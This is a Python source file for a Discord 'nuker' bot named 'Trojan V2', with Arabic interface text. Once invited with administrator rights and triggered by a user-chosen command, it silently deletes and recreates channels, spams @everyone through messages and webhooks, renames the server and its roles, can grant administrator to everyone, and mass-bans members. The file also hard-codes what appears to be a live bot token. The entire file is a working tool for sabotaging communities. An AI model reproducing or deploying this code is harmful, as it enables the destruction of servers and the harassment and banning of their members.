"""
═══════════════════════════════════════════════════════════════════════════════
                        Trojan V2 - Discord Nuker Bot
                    ⚡ تنفيذ سريع ومخفي
                    📁 60 روم ثابت - 60 رتب ثابت
                    ✅ كل شخص إعداداته محفوظة بالـ ID
                    ✅ كل شخص يحدد الأمر الخاص به
═══════════════════════════════════════════════════════════════════════════════
"""

import asyncio
import discord
from discord import app_commands
from discord.ext import commands
import random
import aiohttp

# ═══════════════════════════════════════════════════════════════════════════════
# الإعدادات
# ═══════════════════════════════════════════════════════════════════════════════

BOT_TOKEN = "MTUwNDEyMjE5ODEwMzk0OTQ2Mw.Gw6gx5.lvJkVw0LPKtV1sWT19AyKVtloLJebHOpUBmetY"
OWNER_ID = "1460035924250333376"
PREMIUM_CODE = "lolezlol"

# ═══════════════════════════════════════════════════════════════════════════════
# الثوابت
# ═══════════════════════════════════════════════════════════════════════════════

CHANNEL_COUNT = 60
ROLE_COUNT = 60

# ═══════════════════════════════════════════════════════════════════════════════
# البيانات - كل شخص إعداداته محفوظة بالـ ID
# ═══════════════════════════════════════════════════════════════════════════════

user_settings = {}
premium_users = set()

# ═══════════════════════════════════════════════════════════════════════════════
# البوت
# ═══════════════════════════════════════════════════════════════════════════════

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.bans = True
intents.webhooks = True
intents.message_content = True

bot = commands.Bot(command_prefix="!", intents=intents, help_command=None)


# ═══════════════════════════════════════════════════════════════════════════════
# دوال الإعدادات
# ═══════════════════════════════════════════════════════════════════════════════

def emb(t, d, c=0x5865F2):
    e = discord.Embed(title=f"⚡ {t}", description=d, color=c)
    e.set_footer(text="🔥 Trojan V2")
    return e


def get_s(uid):
    u = str(uid)
    if u not in user_settings:
        user_settings[u] = {
            "ch_name": "nuked",
            "role_name": "TROJAN",
            "spam_type": "normal",
            "spam_msg": "@everyone NUKED BY TROJAN",
            "server_name": "💀 NUKED BY TROJAN",
            "ban_members": True,
            "give_admin_everyone": False,
            "channel_mode": "delete_create",
            "role_option": "rename",
            "execute_cmd": "!تروجان",
            "execution_order": ["server_name", "channels", "spam", "admin", "roles", "ban"]
        }
    return user_settings[u]


def set_s(uid, k, v):
    u = str(uid)
    if u not in user_settings:
        user_settings[u] = get_s(uid)
    user_settings[u][k] = v


def toggle_s(uid, k):
    cur = get_s(uid).get(k, False)
    set_s(uid, k, not cur)
    return not cur


# ═══════════════════════════════════════════════════════════════════════════════
# النيكر
# ═══════════════════════════════════════════════════════════════════════════════

async def nuke(guild, uid):
    s = get_s(uid)
    r = []
    
    # ترتيب التنفيذ
    order = s.get("execution_order", ["server_name", "channels", "spam", "admin", "roles", "ban"])
    
    # دوال التنفيذ
    async def do_server_name():
        try:
            await guild.edit(name=s.get("server_name", "💀 NUKED"))
            r.append("✏️ تغيير اسم السيرفر")
        except: pass
    
    async def do_channels():
        ch_mode = s.get("channel_mode", "delete_create")
        
        if ch_mode == "delete_create":
            async def d_c(c):
                try: await c.delete()
                except: pass
            await asyncio.gather(*[d_c(c) for c in guild.channels])
            r.append("🗑️ حذف جميع الرومات")
            
            cn = s.get("ch_name", "nuked")
            cr = 0
            async def m_c(i):
                nonlocal cr
                try:
                    await guild.create_text_channel(name=f"{cn}{'\u200b'*i}", topic="💀 NUKED BY TROJAN")
                    cr += 1
                except: pass
            await asyncio.gather(*[m_c(i) for i in range(CHANNEL_COUNT)])
            r.append(f"📝 إنشاء {cr} روم جديد")
        
        elif ch_mode == "rename_only":
            cn = s.get("ch_name", "nuked")
            renamed = 0
            for i, ch in enumerate(guild.channels):
                try:
                    await ch.edit(name=f"{cn}{'\u200b'*i}")
                    renamed += 1
                except: pass
            r.append(f"✏️ تغيير اسم {renamed} روم")
        
        else:
            r.append("⏭️ تم تخطي الرومات")
    
    async def do_spam():
        ch_mode = s.get("channel_mode", "delete_create")
        chs = [c for c in guild.channels if isinstance(c, discord.TextChannel)]
        msg = s.get("spam_msg", "@everyone NUKED")
        
        if ch_mode == "skip":
            r.append("⏭️ تم تخطي السبام")
            return
        
        if s.get("spam_type") == "webhook":
            whs = []
            async def mk_w(c):
                try:
                    w = await c.create_webhook(name="TROJAN")
                    whs.append((str(w.id), w.token))
                except: pass
            await asyncio.gather(*[mk_w(c) for c in chs])
            async def s_w(wid, wtok):
                async with aiohttp.ClientSession() as sess:
                    for _ in range(10):
                        try: await sess.post(f"https://discord.com/api/v10/webhooks/{wid}/{wtok}", json={"content": msg})
                        except: pass
            await asyncio.gather(*[s_w(wid, wtok) for wid, wtok in whs])
            r.append("🪝 ويب هوك سبام")
        else:
            async def sp(c):
                for _ in range(10):
                    try: await c.send(msg)
                    except: pass
            await asyncio.gather(*[sp(c) for c in chs])
            r.append("📧 سبام")
    
    async def do_admin():
        if s.get("give_admin_everyone"):
            try:
                everyone_role = guild.default_role
                permissions = discord.Permissions(administrator=True)
                await everyone_role.edit(permissions=permissions)
                r.append("👑 أدمن لـ @everyone")
            except: pass
        else:
            r.append("⏭️ تم تخطي الأدمن")
    
    async def do_roles():
        role_option = s.get("role_option", "rename")
        rn = s.get("role_name", "TROJAN")
        
        if role_option == "rename":
            renamed = 0
            for i, role in enumerate(guild.roles):
                if role.name not in ["@everyone", "@here"]:
                    try:
                        await role.edit(name=f"{rn}{'\u200b'*i}")
                        renamed += 1
                    except: pass
            r.append(f"✏️ تغيير اسم {renamed} رتبة")
        else:
            r.append("⏭️ تم تخطي الرتب")
    
    async def do_ban():
        if s.get("ban_members", True):
            bn = 0
            async def bm(m):
                nonlocal bn
                try:
                    await m.ban(delete_message_days=7)
                    bn += 1
                except: pass
            mems = [m for m in guild.members if not m.bot and m.id != guild.owner_id]
            await asyncio.gather(*[bm(m) for m in mems])
            r.append(f"🔨 حظر {bn} عضو")
        else:
            r.append("⏭️ تم تخطي الحظر")
    
    # تنفيذ بالترتيب
    actions = {
        "server_name": do_server_name,
        "channels": do_channels,
        "spam": do_spam,
        "admin": do_admin,
        "roles": do_roles,
        "ban": do_ban
    }
    
    for step in order:
        if step in actions:
            await actions[step]()
    
    return r


# ═══════════════════════════════════════════════════════════════════════════════
# زر البداية
# ═══════════════════════════════════════════════════════════════════════════════

class StartView(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None)
    
    @discord.ui.button(label="🚀 ابدأ الآن", style=discord.ButtonStyle.success)
    async def start_btn(self, i, b):
        await i.response.send_message(
            embed=emb("🔥 Trojan V2", f"""👋 مرحباً {i.user.mention}!

**✅ إعداداتك محفوظة بالـ ID:** `{i.user.id}`

**📝 لتغيير الأمر:** اضغط زر "تحديد الأمر"
**⚡ للتنفيذ:** أدخل البوت واكتب الأمر في السيرفر

**✅ كل شخص إعداداته خاصة به!**"""),
            view=MainView(i.user.id),
            ephemeral=True
        )


# ═══════════════════════════════════════════════════════════════════════════════
# القائمة الرئيسية
# ═══════════════════════════════════════════════════════════════════════════════

class MainView(discord.ui.View):
    def __init__(self, uid):
        super().__init__(timeout=None)
        self.uid = uid
    
    @discord.ui.button(label="💀 إعداد النيكر", style=discord.ButtonStyle.danger, row=0)
    async def setup(self, i, b):
        await i.response.edit_message(
            embed=emb("💀 الإعداد", f"""**📋 دليل الاستخدام:**

🔄 = **اضغط للتبديل** بين الخيارات
📝 = **اضغط للكتابة** وتغيير النص

**✅ إعداداتك محفوظة بالـ ID:** `{self.uid}`"""),
            view=SetupView(self.uid)
        )
    
    @discord.ui.button(label="📝 تحديد الأمر", style=discord.ButtonStyle.primary, row=0)
    async def set_cmd(self, i, b):
        uid = self.uid
        m = discord.ui.Modal(title="تحديد الأمر")
        m.add_item(discord.ui.TextInput(
            label="الأمر للتنفيذ", 
            custom_id="cmd", 
            default="!تروجان",
            placeholder="مثال: !nuke أو أي أمر تريده"
        ))
        async def cb(mi):
            new_cmd = mi.data["components"][0]["components"][0]["value"].strip()
            if not new_cmd:
                new_cmd = "!تروجان"
            set_s(uid, "execute_cmd", new_cmd)
            await mi.response.edit_message(
                embed=emb("✅ تم التحديد!", f"""**أمر التنفيذ الخاص بك:** `{new_cmd}`

**⚡ للتنفيذ:** أدخل البوت للسيرفر واكتب `{new_cmd}`

**✅ هذا الأمر مرتبط بإعداداتك فقط!**""", 0x00FF00),
                view=MainView(uid)
            )
        m.on_submit = cb
        await i.response.send_modal(m)
    
    @discord.ui.button(label="🔢 ترتيب التنفيذ", style=discord.ButtonStyle.secondary, row=1)
    async def order_btn(self, i, b):
        await i.response.edit_message(
            embed=emb("🔢 ترتيب التنفيذ", self._get_order_text()),
            view=OrderView(self.uid)
        )
    
    def _get_order_text(self):
        s = get_s(self.uid)
        order = s.get("execution_order", ["server_name", "channels", "spam", "admin", "roles", "ban"])
        names = {
            "server_name": "✏️ اسم السيرفر",
            "channels": "📁 الرومات",
            "spam": "📧 السبام",
            "admin": "👑 أدمن @everyone",
            "roles": "👥 الرتب",
            "ban": "🔨 الحظر"
        }
        text = "\n".join([f"**{i+1}.** {names.get(x, x)}" for i, x in enumerate(order)])
        return f"**الترتيب الحالي:**\n\n{text}\n\n**اضغط على زر لتحريكه**"
    
    @discord.ui.button(label="🔗 الحصول على الرابط", style=discord.ButtonStyle.success, row=2)
    async def link(self, i, b):
        uid = self.uid
        url = f"https://discord.com/api/oauth2/authorize?client_id={bot.user.id}&permissions=8&scope=bot"
        
        try:
            pv = discord.ui.View(timeout=None)
            pv.add_item(discord.ui.Button(label="🎯 اضغط هنا لدخول البوت", style=discord.ButtonStyle.url, url=url))
            await i.user.send(embed=emb(
                "🔗 رابط الدعوة", 
                f"""⚡ **اضغط الزر لدخول البوت**

**✅ إعداداتك محفوظة بالـ ID:** `{uid}`

**📝 لتغيير الأمر:** اضغط زر "تحديد الأمر"
**⚡ للتنفيذ:** اكتب الأمر في السيرفر"""
            ), view=pv)
        except:
            pass
        
        v = discord.ui.View(timeout=None)
        v.add_item(discord.ui.Button(label="🎯 اضغط هنا لدخول البوت", style=discord.ButtonStyle.url, url=url))
        v.add_item(discord.ui.Button(label="🔙 رجوع", style=discord.ButtonStyle.secondary))
        
        async def back_cb(inter):
            await inter.response.edit_message(embed=emb("🔥 Trojan", "👋 مرحباً!"), view=MainView(uid))
        v.children[1].callback = back_cb
        
        await i.response.edit_message(
            embed=emb("🔗 تم الإرسال!", f"""**تم إرسال الرابط في الخاص!**

**✅ إعداداتك محفوظة بالـ ID:** `{uid}`
**📝 لتغيير الأمر:** اضغط زر "تحديد الأمر"
**⚡ للتنفيذ:** اكتب الأمر في السيرفر""", 0x00FF00),
            view=v
        )
    
    @discord.ui.button(label="⭐ البريميوم", style=discord.ButtonStyle.secondary, row=2)
    async def prem(self, i, b):
        st = "✅ مفعل" if str(self.uid) in premium_users else "❌ غير مفعل"
        await i.response.edit_message(embed=emb("⭐ بريميوم", f"**حالتك:** {st}"), view=PremiumView(self.uid))


# ═══════════════════════════════════════════════════════════════════════════════
# ترتيب التنفيذ
# ═══════════════════════════════════════════════════════════════════════════════

class OrderView(discord.ui.View):
    def __init__(self, uid):
        super().__init__(timeout=None)
        self.uid = uid
    
    def _get_order_text(self):
        s = get_s(self.uid)
        order = s.get("execution_order", ["server_name", "channels", "spam", "admin", "roles", "ban"])
        names = {
            "server_name": "✏️ اسم السيرفر",
            "channels": "📁 الرومات",
            "spam": "📧 السبام",
            "admin": "👑 أدمن @everyone",
            "roles": "👥 الرتب",
            "ban": "🔨 الحظر"
        }
        text = "\n".join([f"**{i+1}.** {names.get(x, x)}" for i, x in enumerate(order)])
        return f"**الترتيب الحالي:**\n\n{text}\n\n**اضغط زر ⬆️ أو ⬇️ لتحريك**"
    
    async def _move(self, i, item, direction):
        s = get_s(self.uid)
        order = s.get("execution_order", ["server_name", "channels", "spam", "admin", "roles", "ban"])
        
        idx = order.index(item)
        new_idx = idx + direction
        
        if 0 <= new_idx < len(order):
            order[idx], order[new_idx] = order[new_idx], order[idx]
            set_s(self.uid, "execution_order", order)
        
        await i.response.edit_message(embed=emb("🔢 ترتيب التنفيذ", self._get_order_text()), view=self)
    
    @discord.ui.button(label="⬆️ اسم السيرفر", style=discord.ButtonStyle.secondary, row=0)
    async def up_server(self, i, b):
        await self._move(i, "server_name", -1)
    
    @discord.ui.button(label="⬆️ الرومات", style=discord.ButtonStyle.secondary, row=0)
    async def up_channels(self, i, b):
        await self._move(i, "channels", -1)
    
    @discord.ui.button(label="⬆️ السبام", style=discord.ButtonStyle.secondary, row=0)
    async def up_spam(self, i, b):
        await self._move(i, "spam", -1)
    
    @discord.ui.button(label="⬆️ أدمن", style=discord.ButtonStyle.secondary, row=1)
    async def up_admin(self, i, b):
        await self._move(i, "admin", -1)
    
    @discord.ui.button(label="⬆️ الرتب", style=discord.ButtonStyle.secondary, row=1)
    async def up_roles(self, i, b):
        await self._move(i, "roles", -1)
    
    @discord.ui.button(label="⬆️ الحظر", style=discord.ButtonStyle.secondary, row=1)
    async def up_ban(self, i, b):
        await self._move(i, "ban", -1)
    
    @discord.ui.button(label="⬇️ اسم السيرفر", style=discord.ButtonStyle.secondary, row=2)
    async def down_server(self, i, b):
        await self._move(i, "server_name", 1)
    
    @discord.ui.button(label="⬇️ الرومات", style=discord.ButtonStyle.secondary, row=2)
    async def down_channels(self, i, b):
        await self._move(i, "channels", 1)
    
    @discord.ui.button(label="⬇️ السبام", style=discord.ButtonStyle.secondary, row=2)
    async def down_spam(self, i, b):
        await self._move(i, "spam", 1)
    
    @discord.ui.button(label="⬇️ أدمن", style=discord.ButtonStyle.secondary, row=3)
    async def down_admin(self, i, b):
        await self._move(i, "admin", 1)
    
    @discord.ui.button(label="⬇️ الرتب", style=discord.ButtonStyle.secondary, row=3)
    async def down_roles(self, i, b):
        await self._move(i, "roles", 1)
    
    @discord.ui.button(label="⬇️ الحظر", style=discord.ButtonStyle.secondary, row=3)
    async def down_ban(self, i, b):
        await self._move(i, "ban", 1)
    
    @discord.ui.button(label="🔄 إعادة الافتراضي", style=discord.ButtonStyle.danger, row=4)
    async def reset_order(self, i, b):
        default_order = ["server_name", "channels", "spam", "admin", "roles", "ban"]
        set_s(self.uid, "execution_order", default_order)
        await i.response.edit_message(embed=emb("🔢 ترتيب التنفيذ", self._get_order_text()), view=self)
    
    @discord.ui.button(label="🔙 رجوع", style=discord.ButtonStyle.primary, row=4)
    async def back(self, i, b):
        await i.response.edit_message(embed=emb("🔥 Trojan", "👋 مرحباً!"), view=MainView(self.uid))


# ═══════════════════════════════════════════════════════════════════════════════
# قائمة الإعداد
# ═══════════════════════════════════════════════════════════════════════════════

class SetupView(discord.ui.View):
    def __init__(self, uid):
        super().__init__(timeout=None)
        self.uid = uid
        self._upd()
    
    def _upd(self):
        s = get_s(self.uid)
        
        ch_mode = s.get("channel_mode", "delete_create")
        if ch_mode == "delete_create":
            self.ch_mode.label = "🔄 الرومات: حذف وإنشاء"
            self.ch_mode.style = discord.ButtonStyle.danger
        elif ch_mode == "rename_only":
            self.ch_mode.label = "🔄 الرومات: تغيير اسم"
            self.ch_mode.style = discord.ButtonStyle.primary
        else:
            self.ch_mode.label = "🔄 الرومات: لا تلمسها"
            self.ch_mode.style = discord.ButtonStyle.secondary
        
        role_option = s.get("role_option", "rename")
        if role_option == "rename":
            self.role_option.label = "🔄 الرتب: تغيير الأسماء"
            self.role_option.style = discord.ButtonStyle.primary
        else:
            self.role_option.label = "🔄 الرتب: لا تلمسها"
            self.role_option.style = discord.ButtonStyle.secondary
        
        st = "✅" if s.get("give_admin_everyone") else "❌"
        self.give_admin.label = f"🔄 أدمن @everyone ({st})"
        st2 = "✅" if s.get("ban_members", True) else "❌"
        self.ban_members.label = f"🔄 حظر الأعضاء ({st2})"
    
    @discord.ui.button(label="🔄 الرومات: حذف وإنشاء", style=discord.ButtonStyle.danger, row=0)
    async def ch_mode(self, i, b):
        cur = get_s(self.uid).get("channel_mode", "delete_create")
        if cur == "delete_create":
            new = "rename_only"
        elif cur == "rename_only":
            new = "skip"
        else:
            new = "delete_create"
        set_s(self.uid, "channel_mode", new)
        self._upd()
        await i.response.edit_message(view=self)
    
    @discord.ui.button(label="📝 اسم الرومات", style=discord.ButtonStyle.secondary, row=0)
    async def ch_name(self, i, b):
        m = discord.ui.Modal(title="اسم الرومات")
        m.add_item(discord.ui.TextInput(label="الاسم", custom_id="v", default=get_s(self.uid).get("ch_name", "nuked")))
        async def cb(mi):
            set_s(self.uid, "ch_name", mi.data["components"][0]["components"][0]["value"].strip())
            await mi.response.edit_message(embed=emb("✅", f"اسم الرومات: `{get_s(self.uid)['ch_name']}`", 0x00FF00), view=SetupView(self.uid))
        m.on_submit = cb
        await i.response.send_modal(m)
    
    @discord.ui.button(label="🔄 الرتب: تغيير الأسماء", style=discord.ButtonStyle.primary, row=1)
    async def role_option(self, i, b):
        cur = get_s(self.uid).get("role_option", "rename")
        new = "skip" if cur == "rename" else "rename"
        set_s(self.uid, "role_option", new)
        self._upd()
        await i.response.edit_message(view=self)
    
    @discord.ui.button(label="📝 اسم الرتب", style=discord.ButtonStyle.secondary, row=1)
    async def r_name(self, i, b):
        m = discord.ui.Modal(title="اسم الرتب")
        m.add_item(discord.ui.TextInput(label="الاسم", custom_id="v", default=get_s(self.uid).get("role_name", "TROJAN")))
        async def cb(mi):
            set_s(self.uid, "role_name", mi.data["components"][0]["components"][0]["value"].strip())
            await mi.response.edit_message(embed=emb("✅", f"اسم الرتب: `{get_s(self.uid)['role_name']}`", 0x00FF00), view=SetupView(self.uid))
        m.on_submit = cb
        await i.response.send_modal(m)
    
    @discord.ui.button(label="🔄 سبام عادي", style=discord.ButtonStyle.danger, row=2)
    async def spam_n(self, i, b):
        set_s(self.uid, "spam_type", "normal")
        await i.response.edit_message(embed=emb("✅", "سبام عادي", 0x00FF00), view=SetupView(self.uid))
    
    @discord.ui.button(label="🔄 ويب هوك", style=discord.ButtonStyle.danger, row=2)
    async def spam_w(self, i, b):
        set_s(self.uid, "spam_type", "webhook")
        await i.response.edit_message(embed=emb("✅", "ويب هوك", 0x00FF00), view=SetupView(self.uid))
    
    @discord.ui.button(label="📝 رسالة السبام", style=discord.ButtonStyle.primary, row=2)
    async def spam_msg(self, i, b):
        m = discord.ui.Modal(title="رسالة السبام")
        m.add_item(discord.ui.TextInput(label="الرسالة", custom_id="v", style=discord.TextStyle.paragraph, default=get_s(self.uid).get("spam_msg", "@everyone NUKED")))
        async def cb(mi):
            set_s(self.uid, "spam_msg", mi.data["components"][0]["components"][0]["value"].strip())
            await mi.response.edit_message(embed=emb("✅", "تم التحديث", 0x00FF00), view=SetupView(self.uid))
        m.on_submit = cb
        await i.response.send_modal(m)
    
    @discord.ui.button(label="📝 اسم السيرفر", style=discord.ButtonStyle.success, row=3)
    async def sv_name(self, i, b):
        m = discord.ui.Modal(title="اسم السيرفر")
        m.add_item(discord.ui.TextInput(label="الاسم", custom_id="v", default=get_s(self.uid).get("server_name", "💀 NUKED")))
        async def cb(mi):
            set_s(self.uid, "server_name", mi.data["components"][0]["components"][0]["value"].strip())
            await mi.response.edit_message(embed=emb("✅", f"اسم السيرفر: `{get_s(self.uid)['server_name']}`", 0x00FF00), view=SetupView(self.uid))
        m.on_submit = cb
        await i.response.send_modal(m)
    
    @discord.ui.button(label="🔄 أدمن @everyone (❌)", style=discord.ButtonStyle.secondary, row=3)
    async def give_admin(self, i, b):
        toggle_s(self.uid, "give_admin_everyone")
        self._upd()
        await i.response.edit_message(view=self)
    
    @discord.ui.button(label="🔄 حظر الأعضاء (✅)", style=discord.ButtonStyle.danger, row=4)
    async def ban_members(self, i, b):
        toggle_s(self.uid, "ban_members")
        self._upd()
        await i.response.edit_message(view=self)
    
    @discord.ui.button(label="🔙 رجوع", style=discord.ButtonStyle.secondary, row=4)
    async def back(self, i, b):
        await i.response.edit_message(embed=emb("🔥 Trojan", "👋 مرحباً!"), view=MainView(self.uid))


# ═══════════════════════════════════════════════════════════════════════════════
# البريميوم
# ═══════════════════════════════════════════════════════════════════════════════

class PremiumView(discord.ui.View):
    def __init__(self, uid):
        super().__init__(timeout=None)
        self.uid = uid
    
    @discord.ui.button(label="✨ تفعيل", style=discord.ButtonStyle.success)
    async def act(self, i, b):
        if str(self.uid) in premium_users:
            await i.response.edit_message(embed=emb("⚠️", "لديك بريميوم!"), view=MainView(self.uid))
            return
        uid = self.uid
        m = discord.ui.Modal(title="تفعيل")
        m.add_item(discord.ui.TextInput(label="الكود", custom_id="v"))
        async def cb(mi):
            if mi.data["components"][0]["components"][0]["value"].strip() == PREMIUM_CODE:
                premium_users.add(str(uid))
                await mi.response.edit_message(embed=emb("✅", "تم التفعيل!", 0xFFD700), view=MainView(uid))
            else:
                await mi.response.edit_message(embed=emb("❌", "كود خاطئ!", 0xFF0000), view=PremiumView(uid))
        m.on_submit = cb
        await i.response.send_modal(m)
    
    @discord.ui.button(label="🔙 رجوع", style=discord.ButtonStyle.secondary)
    async def back(self, i, b):
        await i.response.edit_message(embed=emb("🔥 Trojan", "👋 مرحباً!"), view=MainView(self.uid))


# ═══════════════════════════════════════════════════════════════════════════════
# الأوامر
# ═══════════════════════════════════════════════════════════════════════════════

@bot.tree.command(name="start", description="بدء استخدام البوت")
async def start_cmd(i):
    await i.response.send_message(
        embed=emb("🚀 Trojan V2", f"""👋 {i.user.mention}

اضغط الزر لبدء الإعداد!

**✅ إعداداتك محفوظة بالـ ID:** `{i.user.id}`
**📝 لتغيير الأمر:** اضغط زر "تحديد الأمر"
**⚡ للتنفيذ:** اكتب الأمر في السيرفر"""),
        view=StartView()
    )


@bot.tree.command(name="spam", description="سبام في أي مكان")
@app_commands.describe(message="الرسالة", count="العدد (حد 10)")
async def spam_cmd(i, message: str, count: int):
    if count > 10: count = 10
    await i.response.send_message(f"🚀 بدأ: `{message}` ({count}x)", ephemeral=True)
    for _ in range(count):
        try: await i.channel.send(message)
        except: pass
        await asyncio.sleep(1)


@bot.tree.command(name="help", description="المساعدة")
async def help_cmd(i):
    await i.response.send_message(embed=emb("❓ المساعدة", """**🔥 Trojan V2**

**طريقة الاستخدام:**
1️⃣ اكتب `/start`
2️⃣ اضغط "📝 تحديد الأمر" واختر الأمر الخاص بك
3️⃣ اضبط إعداداتك
4️⃣ اضغط "الحصول على الرابط"
5️⃣ أدخل البوت للسيرفر
6️⃣ اكتب **الأمر الخاص بك** = تنفيذ فوري!

**✅ كل شخص يحدد الأمر الخاص به!**
**✅ كل شخص إعداداته محفوظة بالـ ID!**
**✅ لا أحد يستخدم إعداداتك غيرك!**

**📁 خيارات الرومات:**
• 🔴 حذف وإنشاء 60 روم جديد
• 🔵 تغيير أسماء الرومات فقط + سبام
• ⚪ لا تلمس الرومات (تخطي)

**👥 خيارات الرتب:**
• 🔵 تغيير أسماء الرتب فقط
• ⚪ لا تلمس الرتب (تخطي)

**الأوامر:**
• `/start` - بدء الاستخدام
• `/spam` - سبام مستقل
• `/help` - المساعدة"""), ephemeral=True)


# ═══════════════════════════════════════════════════════════════════════════════
# الأحداث
# ═══════════════════════════════════════════════════════════════════════════════

@bot.event
async def on_ready():
    try: await bot.tree.sync()
    except: pass
    print(f"""
═══════════════════════════════════════════════════════════════════════════════
                        Trojan V2 - Discord Nuker Bot
═══════════════════════════════════════════════════════════════════════════════
✅ {bot.user.name} | {bot.user.id}

⚡ كل شخص يحدد الأمر الخاص به
✅ كل شخص إعداداته محفوظة بالـ ID
✅ تنفيذ مخفي وسريع
═══════════════════════════════════════════════════════════════════════════════
    """)


@bot.event
async def on_guild_join(guild):
    """دخول البوت للسيرفر - مخفي (لا يرسل شيء)"""
    pass  # لا يرسل أي رسالة


@bot.event
async def on_message(msg):
    """معالجة الرسائل - تنفيذ مخفي بالكامل"""
    
    if msg.guild and not msg.author.bot:
        # الحصول على إعدادات الشخص الذي كتب الرسالة
        uid = str(msg.author.id)
        
        # إنشاء إعدادات افتراضية إذا لم يكن لديه إعدادات
        settings = get_s(uid)
        cmd = settings.get("execute_cmd", "!تروجان")
        
        # التحقق إذا كتب الأمر الصحيح
        if msg.content.strip() == cmd:
            # حذف رسالة الأمر أولاً
            try:
                await msg.delete()
            except:
                pass
            # تنفيذ مباشر بدون أي رسالة
            res = await nuke(msg.guild, uid)
            # إرسال النتيجة في الخاص فقط
            try:
                await msg.author.send(embed=emb("✅ تم!", f"**{msg.guild.name}**\n\n" + "\n".join(res), 0x00FF00))
            except:
                pass
            return
    
    # أوامر المالك
    if isinstance(msg.channel, discord.DMChannel) and not msg.author.bot:
        if str(msg.author.id) == OWNER_ID:
            c = msg.content
            if c.startswith(".add "):
                premium_users.add(c[5:].strip())
                await msg.reply("✅")
            elif c.startswith(".remove "):
                x = c[8:].strip()
                if x in premium_users: premium_users.remove(x)
                await msg.reply("✅")
    
    await bot.process_commands(msg)


# ═══════════════════════════════════════════════════════════════════════════════
# التشغيل
# ═══════════════════════════════════════════════════════════════════════════════

if __name__ == "__main__":
    bot.run(BOT_TOKEN)
